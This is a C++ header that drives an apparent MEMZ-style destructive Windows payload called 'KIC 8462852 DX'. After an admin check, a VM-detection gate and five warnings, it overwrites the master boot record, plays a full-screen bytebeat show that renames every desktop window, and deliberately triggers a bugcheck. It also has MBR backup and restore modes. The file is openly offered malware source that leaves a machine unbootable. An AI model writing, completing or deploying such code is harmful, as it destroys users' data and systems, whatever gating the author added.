// ============================================================================
//  src/app.h -- the destructive edition, assembled.
//
//  Manifest asks for admin, so elevation happens before WinMain. Then:
//
//      elevate (manifest) -> vm check -> gate -> five doors -> MBR -> show -> bugcheck
//
//  The MBR write happens before a single pixel of the show, silently, and the
//  stash is flushed and verified before the write to LBA 0 is attempted. If any
//  step of the disk work fails, the show still runs and the ending is reported
//  on the desktop instead of the machine being taken down.
// ============================================================================
#pragma once

#define WIN32_LEAN_AND_MEAN
#define NOMINMAX

#include "build_id.h"

#include <windows.h>
#include <mmsystem.h>
#include <cmath>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <vector>

#include "gfx.h"
#include "payload_run.h"
#include "bytebeat.h"
#include "vmcheck.h"
#include "mbr.h"
#include "bsod.h"

// Windows 666: the payload this build actually runs.
#include "win666/show.h"
#include "win666/softrender.h"
#include "win666/step.h"
#include "win666/runner.h"
#include "win666/warn.h"

// SetProcessDPIAware is Vista+. XP/2000 have no such export, so it is resolved
// at run time rather than linked: importing it would stop the image loading.
static void dpiAware()
{
    typedef BOOL (WINAPI *Fn)();
    HMODULE user32 = GetModuleHandleW(L"user32.dll");
    if (!user32) return;
    Fn fn = (Fn)GetProcAddress(user32, "SetProcessDPIAware");
    if (fn) fn();
}

// the manifest cannot be honoured before Vista, so say it out loud there
//
// Two bugs lived here. The first version ended with
// `if (!elevated) elevated = true`, i.e. it always returned true, so a
// non-admin XP run reached the disk write and blamed the disk. The fix for that
// built the Administrators SID by hand -- in twelve bytes, with only one
// sub-authority -- so it matched no group on any machine and the check then
// always said "not elevated", on every account including Administrator.
//
// The SID is now built by the API that builds SIDs. S-1-5-32-544 is
// revision 1, two sub-authorities (32 and 544), NT authority 5, which is
// sixteen bytes; writing that by hand is exactly the kind of thing that looks
// right and is not.
static bool isAdmin()
{
    // Vista+: the token carries its own elevation flag.
    HANDLE tok = nullptr;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok))
    {
        DWORD len = 0;
        BYTE buf[64] = {};
        GetTokenInformation(tok, TokenElevation, nullptr, 0, &len);
        if (len && len <= sizeof(buf) &&
            GetTokenInformation(tok, TokenElevation, buf, len, &len))
        {
            bool elevated = (*(DWORD*)buf) != 0;
            CloseHandle(tok);
            return elevated;
        }
        CloseHandle(tok);
    }

    // XP/2000, and the real test the io manager applies before it allows a raw
    // sector write: is the process token in the builtin Administrators group?
    SID_IDENTIFIER_AUTHORITY nt = { { 0, 0, 0, 0, 0, 5 } };
    PSID admins = nullptr;
    if (!AllocateAndInitializeSid(&nt, 2,
                                  SECURITY_BUILTIN_DOMAIN_RID,
                                  DOMAIN_ALIAS_RID_ADMINS,
                                  0, 0, 0, 0, 0, 0, &admins))
        return false;                                  // cannot tell -> say so

    BOOL member = FALSE;
    BOOL ok = CheckTokenMembership(nullptr, admins, &member);
    FreeSid(admins);
    if (ok) return member != FALSE;

    // CheckTokenMembership refused: walk the token's groups and compare the
    // SID by hand rather than guessing either way.
    HANDLE t2 = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &t2)) return false;

    SID_IDENTIFIER_AUTHORITY nt2 = { { 0, 0, 0, 0, 0, 5 } };
    PSID want = nullptr;
    if (!AllocateAndInitializeSid(&nt2, 2, SECURITY_BUILTIN_DOMAIN_RID,
                                  DOMAIN_ALIAS_RID_ADMINS,
                                  0, 0, 0, 0, 0, 0, &want))
    { CloseHandle(t2); return false; }

    DWORD n = 0;
    GetTokenInformation(t2, TokenGroups, nullptr, 0, &n);
    std::vector<BYTE> g(n ? n : 1);
    bool found = false;
    if (n && GetTokenInformation(t2, TokenGroups, g.data(), n, &n))
    {
        auto* tg = (TOKEN_GROUPS*)g.data();
        for (DWORD i = 0; i < tg->GroupCount && !found; ++i)
            found = EqualSid(tg->Groups[i].Sid, want) != FALSE;
    }
    FreeSid(want);
    CloseHandle(t2);
    return found;
}

// the XP edition overrides this with InitiateSystemShutdownEx; the default is
// the real bugcheck used by the Vista+ build
static bool (*g_bugcheck)() = nullptr;

static volatile LONG g_running = 1;
static HWAVEOUT      g_wo      = nullptr;

// ---------------------------------------------------------------------------
//  audio: the same four-buffer ring and the same 8 kHz clock as before, so
//  every movement change in the picture happens on the same sample as the
//  change in the melody
// ---------------------------------------------------------------------------
// ---------------------------------------------------------------------------
//  the track, as a stream
//
//  Two bugs lived here, and both explain "the bytebeat ends halfway":
//
//   1. audioFill() was called for four buffers *before* any of them had been
//      played, so 3200 samples went into the first 0.4 s and the audio ran
//      0.4 s ahead of the clock that drives the picture. The visual reset has
//      been landing on the wrong audio change all along.
//
//   2. The refill loop did not wait for WHDR_DONE -- it waited on an event that
//      was never signalled and then overwrote whatever buffer came next. On a
//      busy frame that drops samples; on XP it just stops.
//
//  Now: exactly AUD_BUFS buffers are queued, each one is refilled only after
//  waveOut has finished with it, and the stream is padded with silence out to
//  the length of the show. The picture runs on the audio clock (g_audT below
//  is what payload_run.h reads), so the two cannot drift apart.
// ---------------------------------------------------------------------------
#define AUD_BUFS     8
#define AUD_SAMPLES  1000

static HANDLE  g_audEvent = nullptr;
static WAVEHDR g_hdr[AUD_BUFS];
static uint8_t g_pcm[AUD_BUFS][AUD_SAMPLES];
static uint32_t g_audT = 0;
static volatile LONG g_audOn = 0;      // 1 once waveOut is actually running

static void audioFill(uint8_t* out, int n)
{
    for (int i = 0; i < n; ++i)
    {
        if (g_audT < SHOW_SAMPLES)
            out[i] = (uint8_t)(128 + trackSample(g_audT));
        else
            out[i] = 128;                        // tail: silence, not a stop
        if (g_audT < 0xFFFFFFFFu) ++g_audT;
    }
}

static DWORD WINAPI audioThread(LPVOID)
{
    WAVEFORMATEX wf = {};
    wf.wFormatTag      = WAVE_FORMAT_PCM;
    wf.nChannels       = 1;
    wf.nSamplesPerSec  = BEAT_RATE;
    wf.wBitsPerSample  = 8;
    wf.nBlockAlign     = 1;
    wf.nAvgBytesPerSec = BEAT_RATE;

    g_audEvent = CreateEventW(nullptr, FALSE, FALSE, nullptr);

    if (waveOutOpen(&g_wo, WAVE_MAPPER, &wf, (DWORD_PTR)g_audEvent, 0, CALLBACK_EVENT)
        != MMSYSERR_NOERROR)
    {
        // no sound device: run the show on the wall clock instead of freezing
        // on a stream that will never move. payload_run.h checks g_audOn.
        g_wo = nullptr;
        return 0;
    }

    for (int i = 0; i < AUD_BUFS; ++i)
    {
        ZeroMemory(&g_hdr[i], sizeof(WAVEHDR));
        audioFill(g_pcm[i], AUD_SAMPLES);
        g_hdr[i].lpData         = (LPSTR)g_pcm[i];
        g_hdr[i].dwBufferLength = AUD_SAMPLES;
        waveOutPrepareHeader(g_wo, &g_hdr[i], sizeof(WAVEHDR));
        waveOutWrite(g_wo, &g_hdr[i], sizeof(WAVEHDR));
    }
    InterlockedExchange(&g_audOn, 1);

    // keep the queue full: refill whichever buffer waveOut has finished with,
    // and only that one
    while (g_running)
    {
        bool queued = false;
        for (int i = 0; i < AUD_BUFS; ++i)
        {
            if (g_hdr[i].dwFlags & WHDR_DONE)
            {
                audioFill(g_pcm[i], AUD_SAMPLES);
                g_hdr[i].dwFlags &= ~WHDR_DONE;
                waveOutWrite(g_wo, &g_hdr[i], sizeof(WAVEHDR));
                queued = true;
            }
        }
        // woken by the driver whenever a buffer completes
        WaitForSingleObject(g_audEvent, queued ? 4 : 20);
    }

    waveOutReset(g_wo);
    for (int i = 0; i < AUD_BUFS; ++i)
        waveOutUnprepareHeader(g_wo, &g_hdr[i], sizeof(WAVEHDR));
    waveOutClose(g_wo);
    g_wo = nullptr;
    InterlockedExchange(&g_audOn, 0);
    if (g_audEvent) { CloseHandle(g_audEvent); g_audEvent = nullptr; }
    return 0;
}

// The picture's clock. It is the audio sample counter whenever audio is
// running, so a visual change and its audio change are the same sample even if
// the machine cannot render 60 frames a second. With no device, it falls back
// to the wall clock so the show is never shorter than it should be.
static double showSeconds(double wallSec)
{
    if (g_audOn)
    {
        double a = (double)g_audT / (double)BEAT_RATE;
        if (a < SHOW_LENGTH) return a;
        return SHOW_LENGTH;
    }
    return wallSec < SHOW_LENGTH ? wallSec : SHOW_LENGTH;
}

// ---------------------------------------------------------------------------
struct Sink
{
    int fired = 0, lastId = -1;
    void operator()(int id, int lvl, double sec) { (void)sec; (void)lvl; ++fired; lastId = id; }
};

// ---------------------------------------------------------------------------
//  the show: GetDC(NULL), never a window
// ---------------------------------------------------------------------------
#ifdef _WIN32
static void runPayload(double seconds)
{
    WinGfx g;
    g.attach();
    if (!g.dc) return;

    SetThreadExecutionState(ES_CONTINUOUS | ES_DISPLAY_REQUIRED | ES_SYSTEM_REQUIRED);
    timeBeginPeriod(1);

    g_running = 1;
    CreateThread(nullptr, 0, audioThread, nullptr, 0, nullptr);

    ShowState st;
    Sink sink;

    LARGE_INTEGER freq, t0;
    QueryPerformanceFrequency(&freq);
    QueryPerformanceCounter(&t0);
    const double FRAME = 1.0 / 60.0;

    for (;;)
    {
        LARGE_INTEGER now;
        QueryPerformanceCounter(&now);
        double wall = (double)(now.QuadPart - t0.QuadPart) / (double)freq.QuadPart;
        if (wall >= seconds) break;

        double sec = showSeconds(wall);
        runShow(g, g, st, sec, sink);

        // salinewin renames every window on the desktop; twice a second is
        // enough and it puts them back at the end
        static double nextRename = 0.0;
        if (sec >= nextRename)
        {
            nextRename = sec + 0.5;
            g.renameWindows(L"KIC8462852DX.exe");
        }

        LARGE_INTEGER end;
        do
        {
            QueryPerformanceCounter(&end);
            double spent = (double)(end.QuadPart - now.QuadPart) / (double)freq.QuadPart;
            if (spent >= FRAME) break;
            Sleep((DWORD)((FRAME - spent) * 500.0));
        } while (true);
    }

    g_running = 0;
    for (int i = 0; i < 60 && g_wo; ++i) Sleep(5);

    // the last thing drawn: it is about to be a bugcheck, so the desktop is
    // not handed back. only the titles go back, so the footage is not left
    // with every window called KIC8462852DX.exe if the crash screen is skipped
    g.restoreWindows();
    g.detach();
}
#else
static void runPayload(double) {}     // the fallback show, Windows only
#endif

// ---------------------------------------------------------------------------
//  the ending when the disk work failed: say so on the desktop, then leave
// ---------------------------------------------------------------------------
static const wchar_t* mbrHint(DWORD err)
{
    switch (err)
    {
    case ERROR_ACCESS_DENIED:              // 5
        return L"the process is not running as an administrator. on XP, the "
               L"account has to be an administrator AND the exe has to be "
               L"started as one -- run as... is not the same thing.";
    case ERROR_INVALID_PARAMETER:          // 87
        return L"the driver refused the sector transfer. every write strategy "
               L"was already tried; this is a disk/controller limit.";
    case ERROR_NOT_READY:                  // 21
    case ERROR_CRC:                        // 23
        return L"the disk would not complete the transfer.";
    case ERROR_WRITE_PROTECT:              // 19
        return L"the disk is write protected (or a virtual disk is marked "
               L"read only in the VM settings).";
    default:
        return L"";
    }
}

static void reportFailure(const wchar_t* why, DWORD err)
{
    wchar_t buf[1024];
    wsprintfW(buf,
              L"the MBR was not written.   [%s]\n\n"
              L"failed at: %s\nerror %lu (0x%08lX)\n\n"
              L"%s\n\n"
              L"the show still ran. nothing on this machine was changed.",
              KIC_BUILD_ID, why, err, err, mbrHint(err));
    MessageBoxW(nullptr, buf, L"KIC 8462852 DX", MB_OK | MB_ICONERROR | MB_TOPMOST);
}

// ---------------------------------------------------------------------------
//  entry
// ---------------------------------------------------------------------------
// ---------------------------------------------------------------------------
//  the ending runner.h asks for when Windows 666 reaches its last scream
//
//  In this edition that is the real bugcheck, and it is why the exe exists.
//  The XP edition substitutes InitiateSystemShutdownEx through g_bugcheck.
// ---------------------------------------------------------------------------
static bool w6DxEnding()
{
    return g_bugcheck ? g_bugcheck() : bugcheck();
}

enum AppMode { APP_RUN = 0, APP_RESTORE = 1, APP_DIAG = 2 };

static int appMain(HINSTANCE hInst, int mode)
{
    if (mode == APP_DIAG)                    // -diag: report, change nothing
    {
        wchar_t rep[2048] = {};
        mbrDiagnose(rep, 2048);
        MessageBoxW(nullptr, rep, L"KIC 8462852 DX - diagnostic",
                    MB_OK | MB_ICONINFORMATION | MB_TOPMOST);
        return 0;
    }

    if (mode == APP_RESTORE)
    {
        bool ok = mbrRestore();
        MessageBoxW(nullptr, ok ? L"the stashed MBR is back at LBA 0."
                                : L"no usable stash found, or the disk refused the write.",
                    L"KIC 8462852 DX - restore",
                    MB_OK | (ok ? MB_ICONINFORMATION : MB_ICONERROR) | MB_TOPMOST);
        return ok ? 0 : 1;
    }

    w6Ending = w6DxEnding;

    dpiAware();
    SetErrorMode(SEM_FAILCRITICALERRORS | SEM_NOGPFAULTERRORBOX);

    // Vista and later elevate through the manifest before this line. XP cannot,
    // so the check happens here -- but the check has been wrong twice now, so it
    // offers to carry on instead of refusing. A denied write is reported by the
    // dialog that knows which step failed.
    if (!isAdmin())
    {
        wchar_t q[900];
        wsprintfW(q,
                  L"not running as an administrator.   [%s]\n\n"
                  L"raw sector writes need an administrator token. this process "
                  L"does not have one.\n\n"
                  L"if you are logged in as Administrator and still see this, the "
                  L"check is wrong and you should carry on -- the disk write will "
                  L"either work or tell you exactly what refused it.\n\n"
                  L"try the disk write anyway?",
                  KIC_BUILD_ID);
        if (MessageBoxW(nullptr, q, L"KIC 8462852 DX",
                        MB_YESNO | MB_ICONWARNING | MB_DEFBUTTON1 | MB_TOPMOST) != IDYES)
            return 0;                                  // nothing checked, written or drawn
    }

    // ---- 2. the machine check
    VmReport vm;
    if (!vmDetect(vm))
    {
        MessageBoxW(nullptr,
                    L"REAL PC DETECTED. GET LOST AND GET A VM TO RUN THIS.",
                    L"KIC 8462852 DX", MB_OK | MB_ICONERROR | MB_TOPMOST);
        return 0;
    }

    // ---- 3. five warnings, serious ones
    if (!warnFive()) return 0;

    // ---- 5. the disk, before anything is drawn
    MbrTarget t;
    bool wrote = false;
    if (mbrOpen(t) && mbrPrepare(t))
    {
        wchar_t path[512];
        mbrBackupPath(path, 512);
        mbrBackupFile(t, path);           // best effort; the stash below is the
                                          // one that matters
        if (mbrStash(t))
            wrote = mbrCommit(t);
    }

    // every failure carries the step that produced it and that step's own
    // error code; a bare GetLastError() here would report a stale code
    DWORD failErr = t.errWrite ? t.errWrite
                  : t.errStash ? t.errStash
                  : t.errVerify ? t.errVerify
                  : t.errRead ? t.errRead
                  : t.errOpen ? t.errOpen
                  : t.errLock;

    // ---- 6. the show, whether or not the disk cooperated
    //
    // Windows 666 ends itself: it plays its own last scream and asks for the
    // bugcheck through its own state machine, so there is no fixed length and
    // no wall clock here. If the window cannot be made, nothing is left to do
    // but fall back to the old show rather than hang on a black screen.
    bool ran = false;
    if (wrote) ran = w6Run(hInst);
    else       runPayload(8.0);

    // ---- 7. the ending
    if (wrote)
    {
        mbrClose(t);
        if (!ran)
        {
            // the window could not be created; still crash, still no way back
            bool down = w6DxEnding();
            if (!down)
                reportFailure(L"the shutdown request was refused by the system.",
                              GetLastError());
            Sleep(4000);
        }
        // otherwise w6Run raised the bugcheck itself
    }

    if (!wrote) reportFailure(t.stage, failErr);
    mbrClose(t);
    return wrote ? 0 : 2;
}
